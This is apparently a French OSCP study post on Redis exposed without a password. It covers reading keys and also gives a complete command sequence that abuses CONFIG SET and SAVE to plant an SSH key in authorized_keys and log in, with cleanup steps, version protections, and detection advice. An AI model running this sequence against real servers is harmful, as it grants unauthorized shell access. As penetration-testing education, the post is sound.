---
lang: fr
title: "Redis : un port ouvert qui écrit des fichiers"
permalink: /posts/redis-an-open-port-that-writes-files/
date: 2026-12-27 12:10:00 +0100
categories: [OSCP Notes, Services]
tags: [oscp, redis, database, linux]
description: "Lire les clés sans casser l'application, comprendre l'écriture de fichiers, et savoir pourquoi Redis 7 l'arrête."
---

## Quand l'utiliser

Quand le port 6379 est ouvert, ou joignable depuis une machine que vous tenez déjà. Redis est une base de données rapide en mémoire, souvent installée sans mot de passe parce qu'« elle n'écoute qu'en interne ».

## Commandes rapides

```bash
redis-cli -h 10.10.10.10 ping
redis-cli -h 10.10.10.10 INFO server
redis-cli -h 10.10.10.10 INFO keyspace
redis-cli -h 10.10.10.10 --scan | head -50
```

`PONG` veut dire que l'accès est ouvert. `NOAUTH` veut dire qu'un mot de passe est exigé : cherchez-le dans la configuration de l'application, ou dans `redis.conf`.

## Comment ça marche

### D'abord, lire

C'est souvent suffisant : sessions, jetons, tâches en attente. La commande dépend du type de la clé, donné par `TYPE <clé>` :

| Type | Commande |
|---|---|
| string | `GET <clé>` |
| hash | `HGETALL <clé>` |
| list | `LRANGE <clé> 0 -1` |
| set | `SMEMBERS <clé>` |
| zset | `ZRANGE <clé> 0 -1 WITHSCORES` |

### Ensuite, écrire

Redis enregistre sa mémoire dans un fichier. Son dossier et son nom peuvent être changés pendant qu'il tourne : qui contrôle Redis écrit donc un fichier **avec les droits du compte Redis**. Notez d'abord les valeurs d'origine :

```bash
redis-cli -h 10.10.10.10 CONFIG GET dir
redis-cli -h 10.10.10.10 CONFIG GET dbfilename
```

Exemple avec une clé SSH, si le compte a un répertoire personnel avec un dossier `.ssh` et un shell :

```bash
ssh-keygen -t ed25519 -f redis_key -N ''
(printf '\n\n'; cat redis_key.pub; printf '\n\n') | redis-cli -h 10.10.10.10 -x SET note_key
redis-cli -h 10.10.10.10 CONFIG SET dir /var/lib/redis/.ssh
redis-cli -h 10.10.10.10 CONFIG SET dbfilename authorized_keys
redis-cli -h 10.10.10.10 SAVE
ssh -i redis_key redis@10.10.10.10
```

Le fichier contient des données binaires autour de votre texte. SSH ignore les lignes qu'il ne comprend pas, d'où les lignes vides autour de la clé. PHP fait de même, ce qui fait d'une racine web une autre cible possible.

Remettez ensuite tout en place :

```bash
redis-cli -h 10.10.10.10 DEL note_key
redis-cli -h 10.10.10.10 CONFIG SET dir /var/lib/redis
redis-cli -h 10.10.10.10 CONFIG SET dbfilename dump.rdb
```

### Pourquoi ça échoue souvent aujourd'hui

| Protection | Depuis | Effet |
|---|---|---|
| mode protégé | 3.2 | sans mot de passe, ne répond qu'en local |
| compte dédié, service isolé | paquets récents | ne peut pas écrire hors de son dossier |
| `enable-protected-configs no` | 7.0 | `dir` et `dbfilename` ne peuvent plus être changés |
| `enable-module-command no` | 7.0 | on ne peut plus charger de modules |

Un cas à part : CVE-2022-0543 donne l'exécution de commandes par Lua. Elle vient des **paquets Debian et Ubuntu**, pas de Redis lui-même : le numéro de version de Redis ne suffit donc pas à dire si un serveur est concerné.

## Erreurs fréquentes

- **`FLUSHALL` avant d'écrire.** Souvent vu dans les guides, il efface toute la base de l'application. Ne le faites jamais sur un système qui n'est pas le vôtre.
- **`KEYS *` sur une grosse base.** Il bloque le serveur pendant son exécution. `--scan`, non.
- **Ne lire que la base 0.** `INFO keyspace` montre les autres : ajoutez `-n 1`.
- **S'attendre à être root.** Redis tourne en général sous son propre compte.

## Détection et atténuation

- Écouter sur `127.0.0.1` ou un réseau dédié, et filtrer le port.
- Définir un mot de passe et, à partir de la version 6, des comptes limités (ACL) sans `CONFIG`, `MODULE` ni `SAVE`.
- Garder les réglages par défaut de la version 7.0, et ne pas lancer le service en root.
- Surveiller les commandes `CONFIG SET dir`, et les fichiers créés par le compte Redis hors de son dossier.

## Références

- [Sécurité de Redis](https://redis.io/docs/latest/operate/oss_and_stack/management/security/)
- [Debian : CVE-2022-0543](https://security-tracker.debian.org/tracker/CVE-2022-0543)
- [MITRE ATT&CK T1190 : Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/)
